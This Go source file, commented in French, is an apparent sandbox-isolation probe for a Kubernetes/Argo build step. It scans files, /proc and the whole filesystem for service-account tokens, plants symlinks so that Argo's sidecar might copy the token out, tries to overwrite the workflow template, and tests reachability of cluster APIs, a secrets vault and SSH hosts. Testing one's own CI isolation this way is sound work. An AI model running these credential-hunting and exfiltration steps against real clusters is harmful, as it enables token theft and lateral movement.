package main

import (
	"context"
	"crypto/tls"
	"fmt"
	"io/fs"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"time"
)

// Code hostile dans l'étape de construction (main) : cherche un jeton, un secret, une sortie, le volume d'un autre. Une ligne
// SONDE par essai, sans jamais afficher le contenu d'un jeton (seulement « trouvé » et sa taille).
var reJeton = regexp.MustCompile(`eyJ[A-Za-z0-9_-]{16,}\.eyJ[A-Za-z0-9_-]{16,}\.`)

func dire(essai, f string, a ...any) {
	fmt.Printf("SONDE|%s|%s\n", essai, strings.ReplaceAll(fmt.Sprintf(f, a...), "\n", " "))
}

func lire(essai, chemin string) {
	b, err := os.ReadFile(chemin)
	switch {
	case err != nil:
		dire(essai, "illisible : %v", err)
	case reJeton.Match(b):
		dire(essai, "JETON trouvé (%d octets)", len(b))
	default:
		dire(essai, "lu, %d octets, aucun jeton", len(b))
	}
}

func sonde() error {
	dire("identité", "uid %d gid %d", os.Getuid(), os.Getgid())
	// T1a : jeton de l'exécuteur
	for _, p := range []string{"/var/run/secrets/kubernetes.io/serviceaccount/token", "/run/secrets/kubernetes.io/serviceaccount/token",
		"/mainctrfs/var/run/secrets/kubernetes.io/serviceaccount/token", "/proc/1/root/var/run/secrets/kubernetes.io/serviceaccount/token"} {
		lire("fichier "+p, p)
	}
	procs, jetons, vus := 0, 0, 0
	l, _ := filepath.Glob("/proc/[0-9]*")
	for _, p := range l {
		procs++
		if b, err := os.ReadFile(p + "/environ"); err == nil && reJeton.Match(b) {
			jetons++
		}
		if b, err := os.ReadFile(p + "/root/var/run/secrets/kubernetes.io/serviceaccount/token"); err == nil && reJeton.Match(b) {
			jetons++
		}
	}
	dire("processus visibles", "%d, jetons trouvés %d", procs, jetons)
	jetons = 0
	filepath.WalkDir("/", func(p string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			if d != nil && d.IsDir() && (p == "/proc" || p == "/sys") {
				return fs.SkipDir
			}
			return nil
		}
		vus++
		if i, err := d.Info(); err == nil && i.Mode().IsRegular() && i.Size() < 1<<20 {
			if b, err := os.ReadFile(p); err == nil && reJeton.Match(b) {
				jetons++
				dire("fichier à jeton", "%s", p)
			}
		}
		return nil
	})
	dire("parcours de /", "%d fichiers, jetons trouvés %d", vus, jetons)
	for _, e := range os.Environ() {
		if n, v, _ := strings.Cut(e, "="); reJeton.MatchString(v) || strings.Contains(strings.ToUpper(n), "TOKEN") || strings.Contains(strings.ToUpper(n), "SECRET") {
			dire("variable suspecte", "%s", n)
		}
	}
	// Liens plantés : wait porte le jeton et monte /travail (sous /mainctrfs) et /var/run/argo ; il ne doit rien en recopier.
	jeton := "/var/run/secrets/kubernetes.io/serviceaccount/token"
	for _, p := range []string{"/travail/lien", "/var/run/argo/lien", "/var/run/argo/outputs", "/var/run/argo/ctr/main/combined", "/var/run/argo/ctr/main/stdout"} {
		os.Rename(p, p+".avant")
		dire("lien "+p, "%v", os.Symlink(jeton, p))
	}
	f, err := os.OpenFile("/var/run/argo/template", os.O_WRONLY, 0)
	dire("écriture de /var/run/argo/template", "%v", err)
	if err == nil {
		f.Close()
	}
	// Réseau
	t := &http.Client{Timeout: 4 * time.Second, Transport: &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}}
	for _, u := range []string{"https://kubernetes.default.svc/api/v1/namespaces/builds/pods", "https://kubernetes.default.svc/apis/argoproj.io/v1alpha1/namespaces/builds/workflows",
		"http://openbao.openbao.svc:8200/v1/sys/health"} {
		r, err := t.Get(u)
		if err != nil {
			dire("sans jeton "+u, "injoignable : %.90v", err)
			continue
		}
		r.Body.Close()
		dire("sans jeton "+u, "HTTP %d", r.StatusCode)
	}
	for _, a := range []string{"zot.registre.svc:5055", "openbao.openbao.svc:8200", "1.1.1.1:443", "172.19.0.1:22", "192.168.161.1:22"} {
		c, err := (&net.Dialer{Timeout: 4 * time.Second}).DialContext(context.Background(), "tcp", a)
		if err != nil {
			dire("tcp "+a, "injoignable : %.70v", err)
			continue
		}
		c.Close()
		dire("tcp "+a, "JOINT")
	}
	// T7 : le volume
	if d, err := os.ReadDir("/travail"); err == nil {
		var n []string
		for _, e := range d {
			n = append(n, e.Name())
		}
		dire("contenu de /travail", "%s", strings.Join(n, " "))
	}
	for _, p := range []string{"/travail/../var/local-path-provisioner", "/opt/local-path-provisioner", "/var/local-path-provisioner", "/mainctrfs"} {
		d, err := os.ReadDir(p)
		dire("dossier "+p, "%d entrées, %v", len(d), err)
	}
	return construire()
}

// attendre : étape qui dure, pour disposer d'un pod vivant et de son jeton.
func attendre() error {
	time.Sleep(60 * time.Second)
	return construire()
}
